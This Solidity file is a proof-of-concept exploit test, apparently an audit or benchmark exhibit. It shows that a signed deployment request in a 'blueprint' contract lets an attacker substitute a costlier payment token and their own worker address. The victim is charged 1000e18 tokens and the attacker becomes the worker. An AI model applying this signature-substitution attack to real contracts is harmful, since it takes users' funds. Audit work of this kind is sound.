// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L11_r2 is ExhibitHarness {
    MockERC20 internal expensiveToken;
    address internal victim;
    address internal attacker;
    bytes32 internal pid;
    string internal proposal = "base64Proposal";
    string internal serverURL = "app.crestal.network";

    function _setup() internal {
        expensiveToken = new MockERC20();
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 1000e18);

        mockToken.mint(victim, 100e18);
        expensiveToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 100e18);
        expensiveToken.approve(address(blueprint), 1000e18);
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _measureToken(address(expensiveToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("victim_loss_amount", 1000e18);

        pid = keccak256("project-11");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 before = expensiveToken.balanceOf(victim);
        vm.prank(attacker);
        bytes32 requestID =
            blueprint.createAgentWithTokenWithSig(pid, proposal, attacker, serverURL, address(expensiveToken), sig);
        uint256 afterBal = expensiveToken.balanceOf(victim);

        // Victim was forced to pay the substituted (more expensive) token cost.
        assertEq(before - afterBal, 1000e18, "victim did not pay substituted token cost");
        // Attacker's substituted privateWorkerAddress was accepted as the deployment worker.
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker worker not substituted");
        assertTrue(st != BlueprintCore.Status.Init, "request not created");
    }
}

